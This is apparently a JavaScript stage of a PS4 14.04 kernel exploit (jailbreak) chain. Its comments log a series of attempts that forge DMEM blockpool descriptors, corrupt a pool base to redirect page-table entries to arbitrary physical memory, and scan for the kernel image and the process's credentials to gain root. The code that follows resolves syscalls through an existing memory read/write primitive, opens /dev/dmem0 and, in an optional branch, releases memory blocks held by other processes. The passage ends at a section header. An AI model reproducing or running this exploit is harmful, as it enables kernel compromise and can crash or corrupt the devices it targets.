(function(){
  // =====================================================================
  // ===================================================================
  // FIRE AK -- THE FREE-COUNTER FORGE, AND A 0..2 GiB KERNEL-IMAGE HUNT.
  //
  // Fire Z established the missing piece by failing cleanly. It gave W ONE real
  // block so the mmap's borrow would leave bitmap B with no real set bit, it
  // planted 256 forged leaf bits, the 655 returned 0 -- and the 654 still
  // answered rc -1 errno 12 with W reading 0x0,0x0,0x0,0x1. So 82629CF0 gates
  // on the free COUNTER, and 826289E0's bts never touches it.
  //
  // 8262CBB0 says where that counter lives, so it is read rather than guessed.
  // Its 0x4010A802 arm copies out pool+0x4C, pool+0x48, pool+0x54, pool+0x50 as
  // freeB, freeA, activeB, activeA -- and activeB at pool+0x54 is confirmed
  // independently by Fire S, whose bit 63 of the qword at W+0x50 showed up as
  // activeB 0x0 -> 0x80000000. The same function also shows the counter moving
  // only on a real import: v15 = size >> 16; *(DWORD *)(pool + 76) += v15.
  //
  // freeB is therefore the high dword of the qword at pool+0x48, and that qword
  // is reachable by the identical bts: 0x8278 + idx*8 - 0x14000 = 0x48 gives
  // idx 0x17BA, so bit n of freeB is bit 32+n. ONE descriptor, 0x1005EEA9, ORs
  // bit 9 into a freeB the mmap left at zero and makes it exactly 512.
  //
  // With the counter satisfied AND bitmap B free of real bits, forged bit
  // position stops mattering and the reach bound becomes W's own 0x10480
  // object -- k <= 0xfff, physical <= 16 GiB.
  //
  // So this sweep is 512 probes at 4 MiB spacing over 0..2044 MiB, reading the
  // first 1 KiB of each (131,072 reads, under 3 s), hunting the kernel IMAGE by
  // the nine 2 MiB-aligned 16-byte prefixes taken from kernel_1404.elf on disk.
  // One match gives kernel_physical_base = probe_phys - delta exactly, and with
  // it the text slide -- after which allproc and our ucred are direct reads.
  //
  // A runtime gate reads W's counters after the 655 and issues no 654 at all
  // unless freeB really came back as 512.
  //
  // FIRE Z -- FIND THE KERNEL IMAGE IN *THIS* BOOT, AND LIFT THE 246 MiB CAP.
  //
  // Two things Fire Y settled. First, its aim was built on pre-reboot evidence:
  // Fire W's DMAP pointers at 94..124 MiB described the PREVIOUS boot, and a
  // dense 11.875 MiB sweep of 94..105 MiB in this one measured zero 0xffffe8ac
  // halves, one coincidental authid match that the field check rejected
  // (uid 0x7, cred+0x60 = 0x0) and one 32-bit ELF. Physical layout is per boot.
  //
  // Second -- and this is the unlock -- the 246 MiB reach ceiling was an
  // artifact, not a structural bound. It existed only because W imported
  // NSWEEP+1 REAL blocks, whose bits share bitmap B with the forged ones, so
  // every forged leaf bit had to sit in a strictly lower leaf qword or tzcnt
  // would hand out a real DMEM block. Fire T already measured the way out: W
  // imports ONE block and the blockpool mmap borrows it
  // (0x1,0,0,0 -> 0x0,0,0,0x1), so bitmap B keeps NO real set bit and tzcnt has
  // nothing to prefer. The bound becomes W's own 0x10480 object -- k <= 0xfff,
  // physical <= 16 GiB -- the entire address space.
  //
  // So Fire Z sweeps 0..1020 MiB at 4 MiB spacing (256 probes, desc = 1+n*64)
  // and reads the first 1 KiB of each, hunting the kernel IMAGE rather than one
  // ~0x100-byte ucred. The image is 13.6 MiB of file-backed PT_LOAD at
  // 0xffffffff82200000, 2 MiB aligned, mapped with 2 MiB superpages, so every
  // 2 MiB-aligned page of it carries a known 16-byte prefix taken from
  // kernel_1404.elf on disk. ONE match gives
  //     kernel_physical_base = probe_phys - delta
  // exactly, and with it the text slide -- after which allproc and our ucred
  // are direct reads and the search is over. Whatever the base's alignment, at
  // least three of the seven first-segment prefixes fall on a 4 MiB grid.
  //
  // Read only. 65,536 reads, under 2 s. Nothing is written through any page.
  //
  // FIRE Y -- ONE CONTIGUOUS 11.875 MiB WINDOW AIMED AT PHYSICAL 94 MiB.
  //
  // Fire X proved the whole chain re-arms on a layout with no hardcoded
  // constants: a joint (q, bit-offset, ORD0) search picked q=0x41, Z=0x1050,
  // ORD0=0xea0 BELOW the prime, 444 live jFree ioctls confirmed it, the gate
  // came back 8/8 byte-exact, the 655 took 235 descriptors and one 654 mapped
  // 124 blocks across 0..246 MiB physical. f6_gate_lands resolved to V+0x278 --
  // the exact offset the 14.02 PoC aimed at, re-derived from a different q.
  //
  // What Fire X did NOT find was our ucred, and that result carries no weight:
  // 124 blocks at 2 MiB spacing is 7.75 MiB of content out of a 246 MiB span,
  // 3.1% coverage. It also measured that reading through the wrapped mapping
  // runs at 46,887 reads/s = 0.36 MiB/s, half the userland rate, so sweeping
  // 246 MiB densely would be eleven minutes of blocked script. Sampling is the
  // wrong shape for a single ~0x100-byte object.
  //
  // So Fire Y spends the identical block budget on ONE UNBROKEN window:
  // desc = DESC0 + n instead of pn*32+1, 190 blocks, physical 94..105.9 MiB,
  // scanned at stride 8 end to end (~33 s).
  //
  // Why 94 MiB: every DMAP pointer Fire W found lives in 94..124 MiB and points
  // back into it -- 0x5e00050 self-referential at 94 MiB+0x50, five in a row at
  // 96 MiB (0x6000b68, 0x62b0000, 0x62d2160, 0x5fd4010), 0x6c94680 at 110 MiB,
  // 0x7b53800 at 124 MiB next to the ASCII "libSceLi". That band is one
  // self-referential allocator arena. Fire X then ruled the upper band out:
  // 138..242 MiB holds four byte-identical SELF/.sprx headers (e_type 0xFE18,
  // e_entry 0) and nothing resembling the kernel's own header (ET_EXEC 0x0002,
  // e_entry 0xffffffff8226a410), so it is file cache, not kernel.
  //
  // A hit is not one 64-bit match: the authid at cred+0x58 is the anchor, then
  // cred+0x00..0x7F is dumped and checked against what was measured live on
  // this box -- uid 1 and cred+0x60 == 0x60. Read only; nothing is written
  // through any swept page.
  //
  // FIRE X -- THE SAME 144 PROBES, SCANNED 1024x DEEPER.
  //
  // Fire W mapped all 144 blocks with ONE 654 (rc 0) and found 12 slots
  // holding real kernel pointers -- 0xffffffff99e49155, 0xffffffff99e6eb2e,
  // 0xffffffff99e78c76, 0xffffffff99eb1a92, 0xffffffff9a1ce288,
  // 0xffffffff9b107d28 -- plus "libSceLi" as ASCII at physical 124 MiB and
  // arrays of 0xffffe8ac DMAP pointers at 64-98 MiB. Their span, 0x12C8BD3,
  // fits inside the image's 28.4 MiB of PT_LOADs, so the kernel is slid but
  // present in this window.
  //
  // Fire W only read the first 64 BYTES of each slot, 2304 reads out of the
  // 9 MiB it had already mapped. The speed probe measured 98,700 reads/s, so
  // reading is nearly free compared with mapping. Fire X keeps the identical
  // mapping and scans the FULL 64 KiB of every slot at stride 4 -- 2.36M
  // reads, about 24 s -- for three signatures at once:
  //
  //   0x425c3a57 = "W:\\B", the head of the kernel's own
  //     "W:\\Build\\J02702003\\sys\\freebsd\\sys\\..." panic strings. The image
  //     holds thousands, so one hit plus the bytes on disk pins the slide and
  //     the image's physical base, and every kernel global becomes a direct
  //     read with no scanning at all.
  //   0x10000011 then 0x38000000 = our measured authid 0x3800000010000011 at
  //     cred+0x58. A hit IS our ucred, and 0x58 bytes below it is the uid
  //     block -- that is root.
  //   0x464c457f = ELF magic.
  //
  // Read only. Nothing is written through any swept page.
  //
  // FIRE W -- THE KERNEL HUNT: 144 PROBES ACROSS 0..286 MiB AT 2 MiB SPACING.
  //
  // Fire V proved the aim 8/8 and read the DMAP base straight out of physical
  // memory: the arrays at physical 64-98 MiB are 64-bit DMAP pointers whose
  // high half is 0xffffe8ac, which solves
  //     DMAP_MIN = 0xFFFF800000000000 | (DMPML4I<<39) | (DMPDPI<<30)
  // to DMPML4I = 0xD1, DMPDPI = 0xB0, rebuilding 0xffffe8ac00000000 EXACTLY.
  // So physical -> kernel VA is now just DMAP_MIN | phys.
  //
  // A blind scan for our ucred is the wrong next move: the harness has no bulk
  // reader (p exposes only read1/2/4/8 and write1/2/4/8), and a stride-8
  // signature scan measures 98,700 reads/s = 0.75 MiB/s, so 34 MiB of kernel
  // heap would take ~45 s of guessing. Finding the kernel IMAGE instead makes
  // every later read direct, with no scanning at all.
  //
  //     desc = n*32 + 1   =>   physical = n * 0x200000
  // n = 0..143 walks physical 0..286 MiB in 2 MiB steps -- the window the UART
  // memory-mode banner implies for a ~216 MiB kernel static region. Every
  // forged k = desc>>6 stays under 72, below W's own real blocks at leaf qword
  // 0x48, so the tzcnt descent hands out the forged bits first and ascending.
  //
  // One 654 maps all 144 blocks to contiguous VA -- it only writes PTEs, a
  // step already proven 8/8 -- then each slot's first 16 dwords are read
  // looking for ELF magic 0x464c457f and for 0xffffffff, the high half of a
  // link-time kernel pointer. 2304 reads is instant at the measured rate.
  // Nothing is written through any swept page.
  //
  // FIRE V -- EIGHT AIMED PHYSICAL PROBES ACROSS 0..224 MiB.
  //
  // Fire U proved arbitrary physical read/write: with the full 48-bit wrap and
  // three forged bitmap-B descriptors, W's 654 produced a userland page that
  // read back 50 of 64 NON-ZERO dwords and accepted 0xc0de1404 on both reads.
  // pgo_alloc bzeroes every DMEM block it hands out, so a non-zero page is not
  // DMEM -- the PTE really was redirected.
  //
  //     physical = (desc << 16) - 0x10000        no unknown term: the full
  //     desc     = (leafqword << 6) | bit        wrap erases the old base
  //
  // Taking bit = 1 gives desc = k*64 + 1 and physical = k * 0x400000, so
  // k = 0,8,16,...,56 walks physical 0..224 MiB in 32 MiB steps -- across the
  // ~216 MiB kernel static region the UART memory-mode banner names.
  //
  // Each probe is its own 654 on its own VA, and each is preceded by a
  // SYNCHRONOUS checkpoint carrying the previous probe's bytes, so if probe i
  // kills the box, probes 0..i-1 are already in the feed. Nothing is written
  // through any swept page -- read only.
  //
  // Ordering matters: W imports NPROBE+1 real blocks and takes its VA
  // reservation BEFORE the 655, so the blockpool mmap's borrow eats a real
  // block at leaf qword 0x44+ instead of one of the forged bits, and leaves
  // freeB == NPROBE. Every forged k is < 64, below W's real blocks, so the
  // tzcnt descent hands out the forged bits first and in ascending order.
  //
  // FIRE U -- THE WRAP PLUS A FORGED BITMAP PATH, AIMED AT PHYSICAL 0.
  //
  // Fire T proved the wrap executes: 48/48 forged descriptors read back, 655
  // returned 0, and V went 0x0,0x0,0x30,0x1 -> 0x30,0x0,0x0,0x1, i.e.
  // 826289E0 consumed all 48 (activeB 48->0, freeB 0->48). What failed was the
  // read-back step: W's 654 returned -1 errno 12 because the blockpool mmap
  // BORROWS a block out of bitmap B (c1 0x1,0,0,0 -> c2 0x0,0,0,0x1), leaving
  // nothing for the 654. W now imports two.
  //
  // Fire U adds three more forged descriptors that build a complete bitmap-B
  // descent inside W, so the 654's tzcnt walk returns desc = 1:
  //     idx = 0x2800 + k   reaches qword k of W's bitmap B
  //     0x100E1000 -> lvl2 (k=0x1040) bit 0   -> W+0x10478
  //     0x100E0000 -> lvl1 (k=0x1000) bit 0   -> W+0x10278
  //     0x100A0001 -> leaf (k=0)      bit 1   -> W+0x8278
  // All three are inside W's 0x10480 object. W's own real block sits at leaf
  // qword 0x44 (lvl2 bit 1), so tzcnt prefers the forged bit 0.
  //
  // The full 48-bit wrap is the point: it forces [W+0x30] to
  // 0xFFFFFFFFFFFF0000 whatever it held, so
  //     physical = (desc<<16) - 0x10000
  // has no unknown term, and desc = 1 lands on physical 0 -- the one page a
  // 64-bit kernel never reads at runtime.
  //
  // pgo_alloc bzeroes every block it hands out (826279e6), so the page reads
  // zero no matter what it points at. The verdict is therefore WRITABILITY,
  // not content.
  //
  // FIRE T -- THE RELEASE WRAP, then a read of the wrapped physical page.
  //
  // Proven on hardware by Fire S: the gate reads 8/8 lanes byte-exact, and a
  // forged descriptor 0x1005EEFF drove 826289E0 to set EXACTLY the aimed bit
  // in a third pool (W.activeB 0x0 -> 0x80000000, V activeB 8->7 freeB 0->1).
  // So W is at V+0x14000 and the index family reaches W+0x30.
  //
  // Fire T swings the same hammer 48 times at idx 0x17B7:
  //     desc = 0x10000000 | (0x17B7<<6) | bit ,  bit = 0x10..0x3F
  //          = 0x1005EDD0 .. 0x1005EDFF          <- the 14.02 PoC's constants
  //     0x8278 + 0x17B7*8 = 0x14030  =>  V+0x14030 == W+0x30
  //  => [W+0x30] |= 0xFFFFFFFFFFFF0000
  // No propagation can fire: 826289E0 only descends when the OLD leaf qword
  // was zero (82628a80 test rsi,rsi / 82628a87 jnz) and [W+0x30] holds W's
  // DMEM base, which is nonzero on the very first descriptor.
  //
  // Then W imports one block and 654s it. On the MAP path the descriptor is a
  // RAW block index (8225cbc0 movsxd rax, dword [r12]; no mask), and
  //     8225ca70 or r13, rdx        ; r13 = 0x...067 | [W+0x30] | attr
  //     8225cbdc lea rcx, [rax+r13] ; PTE = (desc<<16) + r13
  // so physical becomes (J<<16) - 0x10000 instead of 0x2000000000 + (J<<16).
  //
  // W IS LEFT OPEN. Its base is now garbage and its destructor would hand
  // bogus ranges back to the DMEM allocator.
  //
  // FIRE S -- Fire R plus the ONE missing bit in the forged descriptor.
  //
  // Fire R passed the gate 8/8 on the first attempt and the box survived, but
  // the triple read TRIPLE=false with V's counters frozen. 82628850 says why:
  //     82628922  v11 = *result & 0x30000000      ; 2-bit block state
  //     8262892e  if (v11 != 0x10000000) panic("invalid block state: %#x")
  //     82628935  *result = 0
  //     8262893b  *v14++ = v18                    ; only now is it emitted
  // state 00 is dropped in silence, 10 and 11 PANIC, only 01 is consumed.
  // Fire R's 0x5EEFF had state 00, so 826289E0 was handed n = 0 and never ran.
  // The fix is 0x10000000 | (idx<<6) | bit  ->  0x1005EEFF, which is also
  // exactly why the 14.02 PoC's constants read 0x1005EDD0..0x1005EDFF.
  //
  // FIRE R -- the gate with a MAPPED NEIGHBOURHOOD.
  //
  // Fire P's synchronous checkpoints stopped at P10-GATE-IMPORT, so the call
  // that panicked the kernel is the OOB gate import itself, not the grant,
  // not 826289E0, not the teardown. The import maps nothing; what it does is
  //   8262cde6  mov [r11+rax*8], r8      ; A + 0x8278 + idx*8
  // and with idx 0x1800 that is A+0x14278 -- PAST A's whole 0x14000 kmem
  // slab. It only survives if the slab above A is mapped.
  //
  // Fire L/M/P opened 40 groom pools and CLOSED all 40 before opening A.
  // malloc(0x10480) rounds to 0x14000, under vmem's qcache_max, so those
  // slabs went onto the per-CPU bucket LIFO and the next three opens popped
  // them in REVERSE order: A+0x14000 was never V, and once the bucket drained
  // A came off fresh KVA with nothing above it -> Fatal trap 12.
  //
  // Fire R changes exactly one thing: NOTHING is closed until the end of the
  // run. 44 pools are opened and kept open, A/V/W come from fresh ascending
  // slab space, and even a losing attempt keeps its pools. Worst case is now
  // a stray bit in the wrong pool -- harmless, because a pool with
  // freeA+freeB == 0 makes 82627DA0 skip its release walk (82627df0).
  // ===================================================================
  // PS4 14.04 -- FIRE P : GATE (A->V) + TRIPLE PROBE (V->W), CHECKPOINTED
  //
  // WHY THIS AND NOT THE GRANT
  //   Fire M's grant phase (desc = 0x1F000000|t for blocks V never imported)
  //   panicked the kernel. The UART named the call site:
  //       gbase_gvmsw_invalidate_tlb error: vmid:-1
  //       Fatal trap 12: page fault while in kernel mode
  //   Blockpool DMEM is GPU-shared -- 8225CA30 builds the PTE with an
  //   attribute word from [83D2C450 + memType*8] -- so mapping a physical
  //   block that has NO dmem allocation record leaves gbase unable to resolve
  //   a GPU VM context. vmid comes back -1 and the next deref faults.
  //   => mapping unowned physical memory through a blockpool cannot be made
  //      safe by aiming it better. NOTHING here maps unowned memory.
  //
  // WHAT THE 14.02 ROUTE ACTUALLY DID, re-derived on 14.04
  //   It corrupted the pool BASE, not the descriptors: OR 0xFFFFFFFFFFFF0000
  //   into [pool+0x30] so PTE = (desc<<16) + [pool+0x30] + 0x...067 wraps to
  //   low physical (8225cbdc lea rcx,[rax+r13] is an ADD), while every
  //   descriptor stays legitimate and every block keeps its dmem record --
  //   which is exactly why gbase stays happy there and died here.
  //
  // THE GEOMETRY THAT SETTLES THE SHAPE OF THE WHOLE CHAIN
  //   826289E0 takes its base from the pool being released and its index from
  //   82628a72 movzx edi, ax -- UNSIGNED, so the reach is always upward:
  //     base pool+0x8278, idx 0..0xFFFF  ->  pool+0x8278 .. pool+0x87FF8
  //     base pool+0x70   (bit 23 set)    ->  pool+0x70   .. pool+0x8006F
  //   Neither covers pool+0x30, so a pool can NEVER wrap its own base. The
  //   0x17B7 index from the 14.02 log resolves as
  //     0x8278 + 0x17B7*8 = 0x14030
  //   i.e. +0x30 OF THE POOL ONE STRIDE ABOVE. So the chain is three pools:
  //     A  plants a bit in V's bitmap A        (the gate -- proven on hardware)
  //     V  writes into W's +0x30               (needs W at V+0x14000)
  //     W  maps with the wrapped base          (legitimate descriptors)
  //   That is the "GATE 2" Fire H failed, and this fire measures it.
  //
  // THE TRIPLE PROBE -- cheapest and safest possible test for W
  //     0x14050 - 0x8278 = 0xBDD8 ; 0xBDD8/8 = 0x17BB
  //     desc = (0x17BB << 6) | 0x3F = 0x5EEFF      (bit 23 clear -> +0x8278)
  //   so 82628a83 mov [r10+rdi*8], rdx sets bit 63 of the qword at W+0x50,
  //   which is bit 31 of W's activeB -- a counter the destructor provably
  //   IGNORES (82627dea reads only pool+0x48 and pool+0x4C), and which the
  //   0x4010A802 ioctl reports directly. Byte-exact, no GPU mapping, no +0x30,
  //   nothing released to dmem, and W is an EMPTY pool so activeB starts at 0.
  //
  // DURABLE TELEMETRY
  //   probe_ck.js measured sync XHR to POST /t returning 200 and landing in the
  //   feed in order BEFORE the result (CK-1, CK-2, CK-5), while async and
  //   sendBeacon arrived out of order. So every risky call is preceded by a
  //   SYNCHRONOUS checkpoint: if this panics, the feed names the exact step.
  //
  // KNOWN RESIDUAL, DELIBERATE
  //   The gate import does 8262cd5b add [r13+4Ch], r12d -- A's freeB += 1 --
  //   while writing the matching bit OUTSIDE A, and 826289E0 does
  //   82628a4c inc [r12+4Ch] -- V's freeB += 1 -- while writing into W. Both
  //   leave a phantom free count with no bit, and 826289E0/82627DA0 descend
  //   with tzcnt and NO zero check, so those two pools must never be closed
  //   with live counters. They are kept OPEN on purpose. *** Do not close the
  //   page while they are open. *** Losing pools are drained by mmap first
  //   (P4 measured freeB 4->0 that way) and only then closed.
  // =====================================================================
  var r = {}, CKN = 0;
  function CK(tag, detail){
    CKN++;
    try {
      if (typeof window.__gr1404Log === "function")
        window.__gr1404Log("AA" + CKN + "-" + tag, detail == null ? "" : detail);
    } catch (ignored) { }
  }

  var e = libkernelBase.add32(off.k__error);
  function E(){ var qq = callAddr(e); return p.read4(new int64(qq.lo, qq.hi))|0; }
  function h32(v){ return "0x" + (v >>> 0).toString(16); }
  function hx(hi,lo){ return "0x"+(hi>>>0).toString(16)+("00000000"+(lo>>>0).toString(16)).slice(-8); }
  var PRO_DMEM_MANUAL_REQUESTED = false, PRO_DMEM_MANUAL = false, _proDmemDeclined = false;
  try {
    var _dmemQuery = window.__gr1404Query || location.search || location.hash.slice(1) || "";
    var _dmemParams = new URLSearchParams(_dmemQuery);
    PRO_DMEM_MANUAL_REQUESTED = _dmemParams.get("pro_dmem_manual") === "1";
    var _dmemFw = /PlayStation\s+4[\/ ](\d+)\.(\d+)/.exec(navigator.userAgent || "");
    // Opt-in only via URL (?pro_dmem_manual=1). No UI change: the normal
    // GoldHEN/HEN path never sets this param, so this branch stays dormant.
    // model=pro is accepted if present but not required (this host has no
    // model selector); the branch still requires FW 14.04 and, below, a
    // missing prime window plus a free gate bit before touching anything.
    PRO_DMEM_MANUAL = PRO_DMEM_MANUAL_REQUESTED
      && !!_dmemFw && _dmemFw[1] === "14" && parseInt(_dmemFw[2], 16) === 4;
  } catch (_dmemParamErr) { }
  if (PRO_DMEM_MANUAL_REQUESTED && !PRO_DMEM_MANUAL)
    CK("PRO-DMEM-MANUAL-SKIP", "requires browser firmware 14.04; no foreign memory touched");
  function veneerAt(rva){
    var a = libkernelBase.add32(rva>>>0), v = p.read8(a);
    if ((v.low & 0x00ffffff) !== 0xc0c748 || (v.hi >>> 24) !== 0x49) return null;
    var num = ((v.low >>> 24) | ((v.hi & 0x00ffffff) << 8)) >>> 0;
    var plain = p.read1(a.add32(12)) === 0x72 && p.read1(a.add32(13)) === 0x01
             && p.read1(a.add32(14)) === 0xc3;
    return { num: num, plain: plain, addr: a };
  }
  CK("BOOT", "fire AP starting, scanning veneers");
  var WANT = { 5:null, 6:null, 20:null, 24:null, 54:null, 73:null, 477:null, 653:null, 654:null, 655:null,
               // OPTIONAL -- resolved if present, never required
               3:null, 23:null, 25:null, 41:null, 96:null, 100:null, 188:null, 203:null, 204:null, 272:null };
  for (var rva = 0x10000; rva < 0x80000; rva += 8) {
    var vv = veneerAt(rva);
    if (vv && vv.plain && WANT.hasOwnProperty(vv.num) && WANT[vv.num] === null) WANT[vv.num] = vv;
  }
  var need = [5,6,20,24,54,73,477,653,654,655], miss = [];
  var OPT = [3,23,25,96,100,188,203,204,272], optHave = [], optLack = [];
  for (var oi = 0; oi < OPT.length; oi++)
    (WANT[OPT[oi]] ? optHave : optLack).push(OPT[oi]);
  for (var i = 0; i < need.length; i++) if (!WANT[need[i]]) miss.push(need[i]);
  CK("OPTIONAL", "optional veneers present [" + optHave.join(" ")
     + "] absent [" + optLack.join(" ") + "]");
  if (miss.length) { CK("FATAL", "missing veneers " + miss.join(","));
    r.FATAL = "missing veneers: " + miss.join(","); return r; }
  r.uid = callAddr(WANT[24].addr).i32|0;

  var PATH = alloc(0x20); PATH.u8.fill(0);
  var ps = "/dev/dmem0";
  for (var k = 0; k < ps.length; k++) PATH.u8[k] = ps.charCodeAt(k);
  var dfd = callAddr(WANT[5].addr, PATH.addr, 0, 0).i32|0;
  r.dmem0_fd = dfd;
  if (dfd < 0) { CK("FATAL", "open dmem0 errno " + E());
    r.FATAL = "open /dev/dmem0"; return r; }

  var Q = alloc(0x40);
  function dq(sLo,sHi,eLo,eHi,al){
    Q.u8.fill(0);
    Q.dv.setUint32(0x00,sLo>>>0,true); Q.dv.setUint32(0x04,sHi>>>0,true);
    Q.dv.setUint32(0x08,eLo>>>0,true); Q.dv.setUint32(0x0c,eHi>>>0,true);
    Q.dv.setUint32(0x10,al>>>0,true);  Q.dv.setUint32(0x14,0,true);
    var rc = callAddr(WANT[54].addr, dfd, 0xC0208016, Q.addr).i32|0;
    if (rc !== 0) return { rc: rc, errno: E() };
    var aLo=Q.dv.getUint32(0x00,true)>>>0, aHi=Q.dv.getUint32(0x04,true)>>>0;
    var zLo=Q.dv.getUint32(0x18,true)>>>0, zHi=Q.dv.getUint32(0x1c,true)>>>0;
    return { rc:0, paLo:aLo, paHi:aHi, pa:hx(aHi,aLo), sizeLo:zLo, sizeHi:zHi,
             blk: (((aHi - 0x20) >>> 0) * 65536) + ((aLo >>> 16) >>> 0),
             nblk: (((zHi >>> 0) * 65536) + ((zLo >>> 0) >>> 16)) >>> 0 };
  }
  function paOf(b){ return { lo: ((b & 0xFFFF) << 16) >>> 0, hi: (0x20 + (b >>> 16)) >>> 0 }; }
  function jFree(J){
    var a = paOf(J);
    var z = dq(a.lo, a.hi, (a.lo + 0x10000) >>> 0, a.hi, 0x10000);
    return (z.rc === 0) && (z.blk === J);
  }

  // PS4 Pro 14.04 DMEM recovery, armed automatically on 14.04 (the loader
  // injects pro_dmem_manual=1; pass pro_dmem_manual=0 to opt out). The DMEM
  // map itself detects the console model: the browser user agent is identical
  // on Fat/Slim/Pro, but a standard map always has >=12 free blocks in
  // q=0x41 (the proven prime window) and then this branch skips silently.
  // Only on a Pro-style map (the 260..304 MiB prime window is consumed by
  // other processes) does it consider releasing foreign blocks -- and then
  // only after the user accepts one on-console confirm dialog. Declining the
  // dialog frees nothing and simply continues with the normal plan search.
  // Every candidate block must be non-free with no owner record for this
  // WebProcess; each 64 KiB release is checked live before another is
  // attempted. Capped at one 12-block prime window (768 KiB); halts on any
  // mismatch once a release has started.
  if (PRO_DMEM_MANUAL) {
    var _manualGateBits = [];
    for (var _mgb = 1; _mgb <= 53; _mgb++)
      if (jFree(0x1800 * 64 + _mgb)) _manualGateBits.push(_mgb);
    if (!_manualGateBits.length) {
      CK("PRO-DMEM-MANUAL-SKIP", "gate qword 0x1800 has no free supported bit; no memory released");
    } else {
      var _manualFree = [], _manualOwnerMissing = [], _manualPrimeMax = 0;
      for (var _mb = 0; _mb < 64; _mb++)
        _manualFree[_mb] = jFree(0x1040 + _mb);
      for (var _ms = 0; _ms < 64; _ms++) {
        var _mc = 0;
        while (_ms + _mc < 64 && _manualFree[_ms + _mc]) _mc++;
        if (_mc > _manualPrimeMax) _manualPrimeMax = _mc;
      }
      if (_manualPrimeMax >= 12) {
        // Standard Fat/Slim map: the normal plan search owns q=0x41 and this
        // whole branch stays silent -- no owner queries, no dialog, no writes.
        CK("PRO-DMEM-MANUAL-SKIP", "q=0x41 already has " + _manualPrimeMax
           + " consecutive free blocks (standard map, not Pro layout); no memory touched");
      } else {
        for (var _mb2 = 0; _mb2 < 64; _mb2++) {
          _manualOwnerMissing[_mb2] = false;
          if (_manualFree[_mb2]) continue;
          Q.u8.fill(0);
          var _ownerPa = paOf(0x1040 + _mb2);
          Q.dv.setUint32(0, _ownerPa.lo, true);
          Q.dv.setUint32(4, _ownerPa.hi, true);
          var _ownerRc = callAddr(WANT[54].addr, dfd, 0xC0208004, Q.addr).i32|0;
          var _ownerErr = _ownerRc === 0 ? 0 : E();
          _manualOwnerMissing[_mb2] = _ownerRc === -1 && _ownerErr === 2;
        }
        var _manualBestStart = -1, _manualBestBlocks = null;
        for (var _mstart = 0; _mstart <= 52; _mstart++) {
          var _mrelease = [], _mok = true;
          for (var _mi = 0; _mi < 12; _mi++) {
            var _midx = _mstart + _mi;
            if (_manualFree[_midx]) continue;
            if (!_manualOwnerMissing[_midx]) { _mok = false; break; }
            _mrelease.push(0x1040 + _midx);
          }
          if (_mok && _mrelease.length > 0
              && (_manualBestBlocks === null || _mrelease.length < _manualBestBlocks.length)) {
            _manualBestStart = _mstart;
            _manualBestBlocks = _mrelease;
          }
        }
        if (_manualBestStart < 0 || !_manualBestBlocks) {
          CK("PRO-DMEM-MANUAL-SKIP", "no 12-block window has a safe owner-query result; no memory released");
        } else {
          var _manualStartBlk = 0x1040 + _manualBestStart;
          var _manualEndBlk = _manualStartBlk + 12;
          var _manualStartPa = paOf(_manualStartBlk), _manualEndPa = paOf(_manualEndBlk);
          var _manualBytes = _manualBestBlocks.length * 0x10000;
          CK("PRO-DMEM-MANUAL-READY", "candidate " + hx(_manualStartPa.hi, _manualStartPa.lo)
             + ".." + hx(_manualEndPa.hi, _manualEndPa.lo) + "; release pages="
             + _manualBestBlocks.length + "/12; max=768 KiB; gate bits=" + _manualGateBits.length);
          var _manualAccepted = false;
          try {
            _manualAccepted = typeof window.confirm === "function" && window.confirm(
              "PS4 PRO 14.04 DMEM TEST\n\n"
              + "This looks like a PS4 Pro DMEM layout: the map has fewer than "
              + "12 consecutive free blocks in q=0x41, so the jailbreak cannot "
              + "start as-is. The test will try to free "
              + _manualBestBlocks.length + " 64 KiB blocks "
              + "(" + Math.floor(_manualBytes / 1024) + " KiB) in the range "
              + hx(_manualStartPa.hi, _manualStartPa.lo) + " .. "
              + hx(_manualEndPa.hi, _manualEndPa.lo) + ".\n\n"
              + "These blocks are occupied with no browser-process owner record; "
              + "they may belong to the video decoder or another process. Video may "
              + "stop and the browser/XMB may hang. If the release succeeds, the "
              + "jailbreak chain will continue automatically only after map checks. "
              + "You may need to restart the console.\n\n"
              + "Press OK to run the test? Cancel continues without freeing memory."
            );
          } catch (_manualConfirmErr) { _manualAccepted = false; }
          if (!_manualAccepted) {
            // Declining is not fatal: nothing was freed, so the normal plan
            // search below still runs and may yet find a fallback plan.
            CK("PRO-DMEM-MANUAL-CANCEL", "user declined; no foreign memory released; continuing with the normal plan search");
            _proDmemDeclined = true;
          } else {
            // Revalidate the whole proposed span before the first write.
            var _manualValidated = true, _manualNowBlocks = [];
            for (var _mv = 0; _mv < _manualBestBlocks.length; _mv++) {
              var _mvBlk = _manualBestBlocks[_mv];
              if (jFree(_mvBlk)) continue;
              Q.u8.fill(0);
              var _mvPa = paOf(_mvBlk);
              Q.dv.setUint32(0, _mvPa.lo, true);
              Q.dv.setUint32(4, _mvPa.hi, true);
              var _mvRc = callAddr(WANT[54].addr, dfd, 0xC0208004, Q.addr).i32|0;
              var _mvErr = _mvRc === 0 ? 0 : E();
              if (_mvRc !== -1 || _mvErr !== 2) { _manualValidated = false; break; }
              _manualNowBlocks.push(_mvBlk);
            }
            if (!_manualValidated || !_manualNowBlocks.length) {
              CK("PRO-DMEM-MANUAL-HALT", "target changed during confirmation; no release attempted; kernel stage skipped");
              r.HALTED = "DMEM map changed: no memory freed, kernel chain stopped";
              callAddr(WANT[6].addr, dfd);
              return r;
            } else {
              for (var _mr = 0; _mr < _manualNowBlocks.length; _mr++) {
                var _mrBlk = _manualNowBlocks[_mr], _mrPa = paOf(_mrBlk);
                Q.u8.fill(0);
                Q.dv.setUint32(0, _mrPa.lo, true);
                Q.dv.setUint32(4, _mrPa.hi, true);
                Q.dv.setUint32(8, 0x10000, true);
                var _releaseRc = callAddr(WANT[54].addr, dfd, 0x80108015, Q.addr).i32|0;
                var _releaseErr = _releaseRc === 0 ? 0 : E();
                if (_releaseRc !== 0 || !jFree(_mrBlk)) {
                  CK("PRO-DMEM-MANUAL-HALT", "release/check failed at block " + h32(_mrBlk)
                     + " rc=" + _releaseRc + " errno=" + _releaseErr
                     + "; stop before pools/kernel writes; restart console before retry");
                  r.HALTED = "manual Pro DMEM test failed; restart console before retry";
                  callAddr(WANT[6].addr, dfd);
                  return r;
                }
                CK("PRO-DMEM-MANUAL-RELEASED", "block " + h32(_mrBlk)
                   + " address=" + hx(_mrPa.hi, _mrPa.lo) + " size=64 KiB; verified free");
              }
              CK("PRO-DMEM-MANUAL-DONE", _manualNowBlocks.length
                 + " blocks verified free; continue with fresh read-only map enumeration");
            }
          }
        }
      }
    }
  }

  // ===== 0xC0208016 RETURNS THE *LARGEST* FREE RUN, NOT THE FIRST ========
